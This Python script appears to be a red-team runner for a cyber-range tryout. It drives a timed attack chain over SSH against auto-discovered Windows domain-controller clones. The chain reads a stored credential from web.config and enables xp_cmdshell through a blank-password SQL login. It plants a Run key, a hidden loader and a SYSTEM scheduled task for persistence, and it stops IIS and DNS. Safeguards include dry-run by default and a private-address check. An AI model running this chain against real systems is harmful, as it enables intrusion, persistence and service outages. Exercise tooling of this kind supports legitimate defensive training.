#!/usr/bin/env python3
"""Crimson Cell — live attack-chain runner.

Drives the timed red-team chain in ATTACK_CHAIN.md so a tryout stays contested
between the engine's automatic adversary events.

Default schedule (--wave loop): the FULL chain every 30 minutes, first cycle at
T+30m, against every running clone of the scenario.

Safety model:
  * dry-run by default; nothing happens without --execute
  * targets come from --host, a --targets-file, or --targets auto (every
    running VM whose template description carries this scenario's lineage
    marker); no subnet sweeps
  * every resolved target must be a private/loopback address unless
    --allow-public is passed
  * no credential changes, no anti-forensics, no destructive commands
  * wave 6 STOPS the portal site, W3SVC and DNS and does not restart them --
    the blue team restores them; SMB, RDP, LDAP and MSSQL are never touched

Every action is one JSON line in the audit log (--log), for the debrief.

Usage:
    # rehearse a single wave
    run_chain.py --host 10.0.0.50 --wave 6 --dry-run

    # one full chain now
    run_chain.py --host 10.0.0.50 --wave all --execute --password '<pw>'

    # the event: full chain every 30 min, first at T+30m, all clone of the box
    run_chain.py --targets auto --wave loop --start-after 1800 --every 1800 \
        --execute --password '<pw>' --log artifacts/redteam-run.jsonl
"""
from __future__ import annotations

import argparse
import ipaddress
import json
import socket
import sys
import time
import urllib.error
import urllib.request

import os

PORTS = (22, 53, 80, 88, 389, 445, 1433, 3389, 5985, 8081, 2222)
WEB_PATHS = ('/', '/index.php', '/ops.php')

OPERATOR_DEFAULT_USER = 'redteam.operator'


# --------------------------------------------------------------------------
# transports
# --------------------------------------------------------------------------
class Transport:
    """Holds the SSH session (the engagement's foothold transport) and the
    audit sink. Every step goes through `act` so dry-run and logging are
    uniform."""

    def __init__(self, host, user, password, port, execute, log_path,
                 quiet=False, ready_timeout=900):
        self.host, self.user, self.password, self.port = host, user, password, port
        self.execute, self.log_path, self.quiet = execute, log_path, quiet
        self.ready_timeout = ready_timeout
        self._cli = None
        self._sftp = None

    # -- audit --
    def record(self, wave, step, transport, command, result, detail=''):
        entry = {'when': time.time(), 'wave': wave, 'step': step,
                 'transport': transport, 'command': command,
                 'result': result, 'detail': detail}
        if self.log_path:
            with open(self.log_path, 'a', encoding='utf-8') as f:
                f.write(json.dumps(entry) + '\n')

    def say(self, msg):
        if not self.quiet:
            print(msg, flush=True)

    # -- ssh --
    def ssh(self):
        if self._cli is not None:
            return self._cli
        import paramiko
        deadline = time.monotonic() + self.ready_timeout
        last = None
        while True:
            cli = paramiko.SSHClient()
            cli.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            try:
                cli.connect(self.host, username=self.user, password=self.password,
                            port=self.port, timeout=30, auth_timeout=30,
                            banner_timeout=40, allow_agent=False, look_for_keys=False)
                self._cli = cli
                return cli
            except Exception as exc:  # auth/domain/DNS not ready yet
                last = exc
                try:
                    cli.close()
                except Exception:
                    pass
                if time.monotonic() >= deadline:
                    raise SystemExit(
                        f'cannot log in as {self.user}@{self.host} within '
                        f'{int(self.ready_timeout)}s ({last}). A fresh DC clone answers '
                        'SSH only after Active Directory finishes its first-boot restore; '
                        'retry, or point the runner at the local Administrator account.')
                self.say(f'  waiting for {self.user} to be able to log in ({type(last).__name__})...')
                time.sleep(15)

    def run_ps(self, script, timeout=300):
        import paramiko  # noqa: F401  (documented dependency)
        cli = self.ssh()
        sftp = cli.open_sftp()
        with open('/tmp/_redcell_step.ps1', 'w', encoding='utf-8') as f:
            f.write(script)
        sftp.put('/tmp/_redcell_step.ps1', 'C:/Windows/Temp/_redcell_step.ps1')
        sftp.close()
        _, out, err = cli.exec_command(
            'powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass '
            '-File "C:/Windows/Temp/_redcell_step.ps1"', timeout=timeout)
        return out.read().decode('utf8', 'replace').strip(), \
            err.read().decode('utf8', 'replace').strip()

    # -- tcp / http --
    def tcp_open(self, port, timeout=3.0):
        s = socket.socket()
        s.settimeout(timeout)
        try:
            s.connect((self.host, port))
            return True
        except OSError:
            return False
        finally:
            s.close()

    def http_get(self, url, timeout=4):
        # The attack chain never follows a redirect off-box and never posts
        # credentials; it only reads what an unauthenticated visitor can read.
        req = urllib.request.Request(url, method='GET')
        try:
            with urllib.request.urlopen(req, timeout=timeout) as resp:
                return resp.status, resp.read(2048).decode('utf8', 'replace')
        except urllib.error.HTTPError as exc:
            return exc.code, exc.read(512).decode('utf8', 'replace')
        except Exception as exc:  # connection refused, DNS, timeout
            return None, str(exc)

    def close(self):
        if self._cli is not None:
            try:
                self._cli.close()
            except Exception:
                pass
            self._cli = None


# --------------------------------------------------------------------------
# waves
# --------------------------------------------------------------------------
def _ps_many(t: Transport, wave, steps):
    """Run several PowerShell steps in ONE SSH/SFTP round trip.

    Each step's output is delimited by a `##step:<name>` marker, so a wave
    costs one remote process instead of one per finding. This is what keeps a
    full cycle short enough to run between the 30-minute takedowns.
    """
    if not t.execute:
        for name, script, expected in steps:
            t.say(f'  [dry] {name}: {script.strip().splitlines()[0][:70]}')
            t.record(wave, name, 'ssh', script, 'dry', expected)
        return
    parts = ["$ErrorActionPreference='Continue'"]
    for name, script, _ in steps:
        parts.append(f"'##step:{name}'")
        parts.append(script)
    out, err = t.run_ps("\n".join(parts), timeout=600)
    chunks, current = {}, None
    for line in out.splitlines():
        if line.startswith('##step:'):
            current = line[len('##step:'):].strip()
            chunks[current] = []
        elif current is not None:
            chunks[current].append(line)
    for name, script, expected in steps:
        lines = [l for l in chunks.get(name, []) if l.strip()]
        t.say(f'  {name}: ' + (' | '.join(lines[:4]) if lines else '(no output)'))
        t.record(wave, name, 'ssh', script, 'ok' if not err else 'stderr',
                 ('\n'.join(lines) + ('\n' + err[:200] if err else ''))[:600])


def wave_recon(t: Transport, n: int):
    for port in PORTS:
        if not t.execute:
            t.say(f'  [dry] tcp connect {t.host}:{port}')
            t.record(n, f'tcp-{port}', 'tcp', f'connect {t.host}:{port}', 'dry')
            continue
        open_ = t.tcp_open(port)
        t.say(f'  tcp {port:>5} {"OPEN" if open_ else "closed"}')
        t.record(n, f'tcp-{port}', 'tcp', f'connect {t.host}:{port}',
                 'open' if open_ else 'closed')
    for path in WEB_PATHS:
        url = f'http://{t.host}{path}'
        if not t.execute:
            t.say(f'  [dry] GET {url}')
            t.record(n, f'http{path}', 'http', f'GET {url}', 'dry')
            continue
        status, body = t.http_get(url)
        t.say(f'  GET {path:<12} -> {status} {body[:60].strip()!r}')
        t.record(n, f'http{path}', 'http', f'GET {url}', str(status), body[:200])
    url = f'http://{t.host}:8081/'
    if not t.execute:
        t.say(f'  [dry] GET {url}')
        t.record(n, 'http-8081', 'http', f'GET {url}', 'dry')
    else:
        status, body = t.http_get(url)
        t.say(f'  GET :8081       -> {status}')
        t.record(n, 'http-8081', 'http', f'GET {url}', str(status), body[:200])


def _await_ad(t: Transport, timeout=None):
    """A DC clone answers SSH login before AD Web Services finishes starting;
    AD cmdlets are empty in that window. Gate the AD-backed waves on it, the
    same way the scored checks do, so an operator never reads an empty result
    as 'the finding is gone'."""
    if getattr(t, 'ad_ready', False):
        return True
    if not t.execute:
        t.say('  [dry] wait for Active Directory Web Services')
        return True
    limit = timeout or t.ready_timeout
    deadline = time.monotonic() + limit
    while True:
        out, _ = t.run_ps(
            "$ok=$false; try { $null=Get-ADDomain -ErrorAction Stop; "
            "$null=Get-ADUser -Filter * -ResultSetSize 1 -ErrorAction Stop; $ok=$true } catch {}; "
            '$ok', timeout=120)
        if out.strip().lower() == 'true':
            t.say('  AD ready')
            t.ad_ready = True
            return True
        if time.monotonic() >= deadline:
            t.say('  WARNING: AD never answered; the AD steps below will read empty')
            return False
        time.sleep(15)


def _ps_step(t: Transport, wave, step, script, expected, lines=4):
    if not t.execute:
        t.say(f'  [dry] {step}: {script.strip().splitlines()[0][:70]}')
        t.record(wave, step, 'ssh', script, 'dry', expected)
        return
    out, err = t.run_ps(script)
    shown = [l for l in out.splitlines() if l.strip()][:lines]
    t.say(f'  {step}: ' + (' | '.join(shown) if shown else '(no output)'))
    t.record(wave, step, 'ssh', script, 'ok' if not err else 'stderr',
             ('\n'.join(shown) + ('\n' + err[:200] if err else ''))[:600])


def wave_initial_access(t: Transport, n: int):
    # Read-only: prove the default credential and the extra site are live.
    _await_ad(t)
    _ps_many(t, n, [
        ('smb-shares',
         "foreach ($s in Get-SmbShare -ErrorAction Ignore) { "
         "'{0} -> {1}' -f $s.Name, $s.Path }",
         'share C and REDCELL-DROP are enumerated'),
        ('default-cred-blob',
         "Get-Content 'C:\\inetpub\\redcell\\web.config' -ErrorAction Ignore | "
         "Select-String 'Password'",
         'web.config still carries the shipped default credential'),
        ('site-admin-account',
         "$u = Get-ADUser -Filter \"SamAccountName -eq 'iiswebadmin'\" "
         "-Properties Enabled,PasswordNeverExpires -ErrorAction Ignore; "
         "if ($u) { 'iiswebadmin enabled={0} pwdNeverExpires={1}' -f $u.Enabled, "
         "$u.PasswordNeverExpires } else { 'iiswebadmin absent' }",
         'the default site administrator still authenticates'),
    ])



def wave_execution(t: Transport, n: int):
    sql = (
        "function Q($q) {\n"
        "  $cn = New-Object System.Data.SqlClient.SqlConnection("
        "'Server=localhost;Database=master;User Id=redcell_guest;Password=;"
        "Encrypt=False;TrustServerCertificate=True')\n"
        "  try { $cn.Open(); $cmd=$cn.CreateCommand(); $cmd.CommandText=$q; "
        "return $cmd.ExecuteScalar() } catch { return ('ERR ' + $_.Exception.Message) } "
        "finally { try { $cn.Close() } catch {} }\n"
        "}\n"
        "try { $null = Get-Command Invoke-Sqlcmd -ErrorAction Stop } catch { }\n"
        "'sysadmin=' + (Q \"SELECT IS_SRVROLEMEMBER('sysadmin')\")\n"
        "Q \"EXEC sp_configure 'show advanced options',1; RECONFIGURE;\" | Out-Null\n"
        "Q \"EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE;\" | Out-Null\n"
        "'xp_cmdshell=' + (Q \"EXEC xp_cmdshell 'whoami'\")\n"
    )
    _ps_many(t, n, [
        ('mssql-blank-login', sql,
         'blank-password SQL login is sysadmin and reaches xp_cmdshell'),
        ('smb-drop-write',
         "Set-Content -Path 'C:\\ProgramData\\RedCell\\drop\\wave{0}-beacon.txt' "
         "-Value 'red cell beacon' -Encoding ascii -ErrorAction Ignore; "
         "'wrote beacon'".format(n),
         'drop share accepts a write'),
    ])



def wave_escalate(t: Transport, n: int):
    # Read-only demonstration of the AD paths; never changes a credential.
    _await_ad(t)
    _ps_many(t, n, [
        ('guest-domain-admin',
         "Import-Module ActiveDirectory -ErrorAction Ignore; "
         "$m = @(Get-ADGroupMember 'Domain Admins' -ErrorAction Ignore | "
         "ForEach-Object { $_.SamAccountName }); "
         "'guest_in_da=' + ($m -contains 'Guest')",
         'Guest is a Domain Admin'),
        ('ou-password-acl',
         "Import-Module ActiveDirectory -ErrorAction Ignore; "
         "$dn = 'OU=RedCell Ops,' + (Get-ADDomain).DistinguishedName; "
         "$a = @((Get-Acl \"AD:$dn\").Access | Where-Object "
         "{ $_.IdentityReference -match 'Everyone|S-1-1-0' }); "
         "'everyone_aces=' + $a.Count",
         'the Ops OU grants Everyone password rights'),
        ('reversible-encryption',
         "Import-Module ActiveDirectory -ErrorAction Ignore; "
         "$u = @(Get-ADUser -Filter * -Properties AllowReversiblePasswordEncryption "
         "-ErrorAction Ignore | Where-Object { $_.AllowReversiblePasswordEncryption } | "
         "ForEach-Object { $_.SamAccountName }); "
         "'reversible=' + ($u -join ',')",
         'at least one account stores a recoverable password'),
    ])



def wave_persist(t: Transport, n: int):
    tag = f'RedCellWave{n}'
    _ps_many(t, n, [
        ('run-key',
         "Set-ItemProperty 'HKLM:\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run' "
         f"-Name '{tag}' -Value 'cmd.exe /c start \"\" /min cmd.exe' -Type String "
         "-ErrorAction Ignore; " + f"'run key {tag} planted'",
         'a new Run value appears after this wave'),
        ('temp-loader',
         f"Set-Content -Path 'C:\\Windows\\Temp\\{tag.lower()}.ps1' -Value "
         "'Start-Process \"$env:windir\\System32\\cmd.exe\" -WindowStyle Hidden' "
         "-Encoding ascii -ErrorAction Ignore; " + f"'loader {tag} planted'",
         'a new .ps1 appears in the staging directory'),
        ('scheduled-task',
         f"$a = New-ScheduledTaskAction -Execute 'C:\\Windows\\System32\\cmd.exe' "
         f"-Argument '/c start \"\" /min cmd.exe'; "
         f"$tr = New-ScheduledTaskTrigger -Once -At (Get-Date).AddMinutes(2) "
         f"-RepetitionInterval (New-TimeSpan -Minutes 15); "
         f"$p = New-ScheduledTaskPrincipal -UserId 'S-1-5-18' "
         f"-LogonType ServiceAccount -RunLevel Highest; "
         f"Register-ScheduledTask -TaskName '{tag}' -Action $a -Trigger $tr "
         f"-Principal $p -Description 'ops telemetry' -Force | Out-Null; "
         f"'task {tag} registered'",
         'a new SYSTEM task runs cmd.exe every 15 minutes'),
    ])



def wave_disrupt(t: Transport, n: int, site: str):
    """Disrupt the scored web and name services without destroying them.

    Stops the portal site, W3SVC and DNS, and nothing else. SMB, RDP, LDAP and
    MSSQL are never touched: disabling LanmanServer was tried and removed -- on
    a DC it breaks domain logon (NETLOGON rides SMB) without even closing port
    445, so it costs the operator a foothold and the blue team nothing scored.
    Nothing is ever restarted.
    """
    steps = [
        ('loot-drop',
         "Set-Content -Path 'C:\\ProgramData\\RedCell\\drop\\wave{0}-loot.txt' "
         "-Value 'engagement loot marker' -Encoding ascii -ErrorAction Ignore; "
         "'loot dropped'".format(n),
         'loot lands in the write-able share (must precede the SMB stop)'),
        ('confirm-kept-up',
         "$p = @(445,3389,389,1433); $r = @(); "
         "foreach ($port in $p) { $r += ('{0}={1}' -f $port, "
         "@(Get-NetTCPConnection -LocalPort $port -State Listen -ErrorAction Ignore).Count) }; "
         "'listeners ' + ($r -join ' ')",
         'SMB/RDP/LDAP/MSSQL still listening (this wave must not touch them)'),
        ('stop-website',
         "Import-Module WebAdministration -ErrorAction Ignore; "
         f"$s = Get-Website -Name '{site}' -ErrorAction Ignore; "
         f"if ($s) {{ Stop-Website -Name '{site}' -ErrorAction Ignore; "
         f"Start-Sleep -Seconds 2; 'site=' + (Get-Website -Name '{site}').State }} "
         f"else {{ 'site {site} absent' }}",
         'the portal site stops serving (site-level, reversible)'),
        ('stop-w3svc',
         "'before=' + (Get-Service W3SVC).Status; "
         "Stop-Service W3SVC -Force -ErrorAction Ignore; Start-Sleep -Seconds 3; "
         "'after=' + (Get-Service W3SVC).Status + "
         " ' listeners=' + @(Get-NetTCPConnection -LocalPort 80 -State Listen -ErrorAction Ignore).Count",
         'WWW Publishing stops: HTTP is down, IIS config remains intact'),
        ('stop-dns',
         "'before=' + (Get-Service DNS).Status; "
         "Stop-Service DNS -Force -ErrorAction Ignore; Start-Sleep -Seconds 3; "
         "'after=' + (Get-Service DNS).Status + "
         " ' listeners=' + @(Get-NetTCPConnection -LocalPort 53 -State Listen -ErrorAction Ignore).Count",
         'DNS stops: name service down until restored (SSH survives this)'),
    ]
    _ps_many(t, n, steps)


# --------------------------------------------------------------------------
# fleet targeting: every clone of this template
# --------------------------------------------------------------------------
def _proxmox_creds():
    """Proxmox API credentials from the environment, then tests/proxmox/.env.

    Read-only discovery uses the same credentials boxbuilder already documents;
    the runner never writes to Proxmox."""
    import os
    env = dict(os.environ)
    if not env.get('PROXMOX_TOKEN_SECRET'):
        for candidate in ('tests/proxmox/.env', '.env'):
            if not os.path.isfile(candidate):
                continue
            for line in open(candidate, encoding='utf-8'):
                line = line.strip()
                if '=' in line and not line.startswith('#'):
                    k, v = line.split('=', 1)
                    env.setdefault(k.strip(), v.strip().strip('"').strip("'"))
            break
    need = ('PROXMOX_URL', 'PROXMOX_USER', 'PROXMOX_TOKEN_NAME', 'PROXMOX_TOKEN_SECRET')
    missing = [k for k in need if not env.get(k)]
    if missing:
        raise SystemExit('fleet discovery needs ' + ', '.join(missing))
    verify = env.get('PROXMOX_VERIFY_SSL', '0').lower() in ('1', 'true', 'yes')
    return env, verify


def _proxmox_get(env, verify, path):
    import json, ssl, urllib.request
    base = env['PROXMOX_URL'].rstrip('/')
    if not base.startswith(('http://', 'https://')):
        base = 'https://' + base
    token = (f"PVEAPIToken={env['PROXMOX_USER']}!"
             f"{env['PROXMOX_TOKEN_NAME']}={env['PROXMOX_TOKEN_SECRET']}")
    req = urllib.request.Request(f'{base}/api2/json{path}')
    req.add_header('Authorization', token)
    ctx = None
    if base.startswith('https://'):
        ctx = ssl.create_default_context() if verify else ssl._create_unverified_context()
    with urllib.request.urlopen(req, timeout=30, context=ctx) as resp:
        return json.loads(resp.read().decode('utf-8', 'replace')).get('data')


def discover_targets(match: str, name_prefix: str = None, node: str = None,
                     include_stopped: bool = False):
    """Return [{vmid, name, ip}] for the competition VMs.

    A full Proxmox clone inherits its template's description, so the
    `huitz-template: <scenario>` marker stamped by boxbuilder identifies every
    box built from that scenario even when the portal names clones its own way.
    Boxes with no guest-agent address are returned with ip=None and reported by
    the caller, never guessed."""
    import os
    env, verify = _proxmox_creds()
    node = node or os.environ.get('PROXMOX_NODE') or env.get('PROXMOX_NODE')
    if node:
        nodes = [node]
    else:
        try:
            nodes = [n['node'] for n in (_proxmox_get(env, verify, '/nodes') or [])
                     if n.get('status') == 'online']
        except Exception as exc:
            raise SystemExit(f'cannot list Proxmox nodes: {exc}')
    if not nodes:
        raise SystemExit('fleet discovery found no online Proxmox node')
    wanted = (match or '').strip().lower()
    out = []
    for n in nodes:
        try:
            vms = _proxmox_get(env, verify, f'/nodes/{n}/qemu') or []
        except Exception:
            continue
        for vm in vms:
            if vm.get('template'):
                continue
            if not include_stopped and vm.get('status') != 'running':
                continue
            name = str(vm.get('name') or '')
            if name_prefix and not name.lower().startswith(name_prefix.lower()):
                continue
            try:
                cfg = _proxmox_get(env, verify,
                                   f"/nodes/{n}/qemu/{int(vm['vmid'])}/config") or {}
            except Exception:
                continue
            desc = str(cfg.get('description') or '')
            if wanted and wanted not in desc.lower() and wanted not in name.lower():
                continue
            ip = None
            try:
                data = _proxmox_get(
                    env, verify,
                    f"/nodes/{n}/qemu/{int(vm['vmid'])}/agent/network-get-interfaces") or {}
                for iface in data.get('result') or []:
                    for addr in iface.get('ip-addresses') or []:
                        value = str(addr.get('ip-address') or '')
                        if (addr.get('ip-address-type') == 'ipv4'
                                and value and not value.startswith(('127.', '169.254.'))):
                            ip = value
                            break
                    if ip:
                        break
            except Exception:
                pass
            out.append({'vmid': int(vm['vmid']), 'name': name, 'ip': ip})
    return out


WAVES = {
    1: ('recon', wave_recon),
    2: ('initial-access', wave_initial_access),
    3: ('execution', wave_execution),
    4: ('escalate', wave_escalate),
    5: ('persist', wave_persist),
    6: ('disrupt', wave_disrupt),
}


# --------------------------------------------------------------------------
# main
# --------------------------------------------------------------------------
def private_host(host: str) -> bool:
    try:
        addr = ipaddress.ip_address(socket.gethostbyname(host))
    except Exception:
        return False
    return addr.is_private or addr.is_loopback or addr.is_link_local


def main(argv=None) -> int:
    ap = argparse.ArgumentParser(description=__doc__,
                                 formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument('--host', default=None,
                    help='the single box under test (or use --targets auto/file)')
    ap.add_argument('--targets', choices=('host', 'auto', 'file'), default=None,
                    help='host (default) = --host; auto = every running clone of '
                         'this scenario (found via the template lineage marker); '
                         'file = one address per line in --targets-file')
    ap.add_argument('--match', default='Crimson Cell Tryouts',
                    help='auto: substring of the template description/name (default: scenario)')
    ap.add_argument('--name-prefix', default=None,
                    help='auto: also require the VM name to start with this')
    ap.add_argument('--targets-file', default=None,
                    help='file: path to one host address per line')
    ap.add_argument('--confirm-fleet', action='store_true',
                    help='required for --targets auto with --execute: without it, '
                         'auto discovery lists what it would hit and exits, so a '
                         'shared hypervisor cannot be attacked by accident')
    ap.add_argument('--site', default='RedCellPortal',
                    help='wave 6: the IIS site to stop (default: RedCellPortal)')
    ap.add_argument('--start-after', type=int, default=1800,
                    help='seconds after launch before the first cycle (default 1800 = T+30m)')
    ap.add_argument('--cycles', type=int, default=0,
                    help='scheduled mode: how many full chains to run (0 = forever)')
    ap.add_argument('--disrupt-after', type=int, default=1800,
                    help='no service takedown before this many seconds into the '
                         'run (default 1800 = T+30m); wave 6 is reported as '
                         'deferred instead of running')
    ap.add_argument('--force-disrupt', action='store_true',
                    help='allow wave 6 before --disrupt-after (rehearsals only)')
    ap.add_argument('--wave', default='all',
                    help='1..6, "all", or "loop" (see --waves/--every)')
    ap.add_argument('--waves', type=int, default=6, help='loop: how many waves')
    ap.add_argument('--every', type=int, default=900, help='loop: seconds between waves')
    ap.add_argument('--user', default=OPERATOR_DEFAULT_USER,
                    help='SSH foothold account (default: the planted operator)')
    ap.add_argument('--password', default=None,
                    help='forwarded to the SSH provider; prefer $REDTEAM_PASSWORD')
    ap.add_argument('--port', type=int, default=22)

    ap.add_argument('--execute', action='store_true',
                    help='actually run the chain (default is dry-run)')
    ap.add_argument('--allow-public', action='store_true',
                    help='permit a non-private --host (unusual for a range)')
    ap.add_argument('--log', default=None, help='JSONL audit log path')
    ap.add_argument('--quiet', action='store_true')
    ap.add_argument('--ready-timeout', type=int, default=900,
                    help='seconds to wait for the account to be able to log in '
                         '(a fresh DC clone initialises AD first)')
    args = ap.parse_args(argv)

    password = args.password or os.environ.get('REDTEAM_PASSWORD')
    if args.execute and not password and args.wave != '1':
        print('error: --execute needs --password or $REDTEAM_PASSWORD', file=sys.stderr)
        return 2
    if not args.allow_public:
        for candidate in ([args.host] if args.host else []) + \
                ([args.targets_file] if args.targets_file else []):
            pass  # file entries are validated after parsing, below
    targets = []
    if args.targets in ('auto', 'file'):
        if args.targets == 'file':
            if not args.targets_file:
                print('error: --targets file needs --targets-file', file=sys.stderr)
                return 2
            for line in open(args.targets_file, encoding='utf-8'):
                value = line.split('#', 1)[0].strip()
                if value:
                    targets.append({'vmid': None, 'name': value, 'ip': value})
        else:
            found = discover_targets(args.match, args.name_prefix)
            for item in found:
                if item['ip']:
                    targets.append(item)
                else:
                    print(f"  skipping {item['vmid']} {item['name']}: no guest-agent IPv4 "
                          '(not booted, or the guest agent is not running)', flush=True)
            if not targets:
                print(f'error: no running clone matched {args.match!r}', file=sys.stderr)
                return 2
            print(f'discovered {len(targets)} target(s): ' +
                  ', '.join(f"{t['name']}({t['ip']})" for t in targets), flush=True)
            if args.execute and not args.confirm_fleet:
                print('refusing to attack every clone on this hypervisor without '
                      '--confirm-fleet: confirm the list above is the range you own',
                      file=sys.stderr)
                return 2
    else:
        if not args.host:
            print('error: give --host, or --targets auto/file', file=sys.stderr)
            return 2
        targets = [{'vmid': None, 'name': args.host, 'ip': args.host}]

    if not args.allow_public:
        bad = [t['ip'] for t in targets if not private_host(t['ip'])]
        if bad:
            print(f'error: not private/loopback: {", ".join(bad)}; '
                  'refusing to run (pass --allow-public for a public-space range)',
                  file=sys.stderr)
            return 2

    started_at = time.monotonic()
    def run_wave(n: int, t: Transport):
        name, fn = WAVES[n]
        elapsed = time.monotonic() - started_at
        if fn is wave_disrupt and not args.force_disrupt:
            if elapsed < args.disrupt_after:
                print(f'\n=== wave {n} — {name} (deferred: '
                      f'{int(args.disrupt_after - elapsed)}s until the '
                      f'{int(args.disrupt_after)}s mark) ===', flush=True)
                return
        print(f'\n=== wave {n} — {name} (T+{int(elapsed)}s) ===', flush=True)
        wave_started = time.monotonic()
        if fn is wave_disrupt:
            fn(t, n, args.site)
        else:
            fn(t, n)
        print(f'  wave took {time.monotonic() - wave_started:.1f}s', flush=True)

    if args.wave == 'loop':
        # Scheduled mode: one FULL chain every --every seconds, first one at
        # --start-after (T+30m by default). Re-discovery runs each cycle so
        # boxes provisioned or replaced mid-event are picked up.
        if args.execute and not password:
            print('error: scheduled runs need --password or $REDTEAM_PASSWORD',
                  file=sys.stderr)
            return 2
        print(f'scheduler: first chain in {args.start_after}s, then every '
              f'{args.every}s, cycles={args.cycles or "forever"}', flush=True)
        if args.start_after > 0:
            time.sleep(args.start_after)
        cycle = 0
        while True:
            cycle += 1
            if args.targets == 'auto':
                targets_now = [t for t in discover_targets(args.match, args.name_prefix) if t['ip']]
                if not targets_now:
                    print(f'[{time.strftime("%H:%M:%S")}] cycle {cycle}: no targets up',
                          flush=True)
                else:
                    print(f'[{time.strftime("%H:%M:%S")}] cycle {cycle}: '
                          f'{len(targets_now)} target(s)', flush=True)
                    targets = targets_now
            for target in targets:
                print(f'[{time.strftime("%H:%M:%S")}] cycle {cycle} '
                      f'target {target["name"]} ({target["ip"]})', flush=True)
                t = Transport(target['ip'], args.user, password, args.port,
                              args.execute, args.log, args.quiet, args.ready_timeout)
                try:
                    for n in sorted(WAVES):
                        run_wave(n, t)
                except SystemExit as exc:
                    print(f'  target skipped: {exc}', flush=True)
                finally:
                    t.close()
            if args.cycles and cycle >= args.cycles:
                return 0
            print(f'--- sleeping {args.every}s until the next full chain ---', flush=True)
            time.sleep(args.every)

    if args.wave == 'all':
        nums = sorted(WAVES)
    else:
        # Accept "3", "1,3,5" and "1-5" so a partial rehearsal does not need
        # five invocations (and five SSH sessions).
        selected = []
        try:
            for part in args.wave.split(','):
                part = part.strip()
                if '-' in part:
                    lo, hi = part.split('-', 1)
                    selected.extend(range(int(lo), int(hi) + 1))
                elif part:
                    selected.append(int(part))
        except ValueError:
            print(f'error: unknown wave {args.wave!r}', file=sys.stderr)
            return 2
        nums = sorted({n for n in selected if n in WAVES})
        if not nums:
            print('error: wave must be 1..6, a list/range of those, "all" or "loop"',
                  file=sys.stderr)
            return 2

    for target in targets:
        if len(targets) > 1:
            print(f'\n### target {target["name"]} ({target["ip"]})', flush=True)
        t = Transport(target['ip'], args.user, password, args.port,
                      args.execute, args.log, args.quiet, args.ready_timeout)
        try:
            for n in nums:
                run_wave(n, t)
        finally:
            t.close()
    if not args.execute:
        print('\n(dry run — nothing was changed; pass --execute to run)', flush=True)
    return 0


if __name__ == '__main__':
    sys.exit(main())
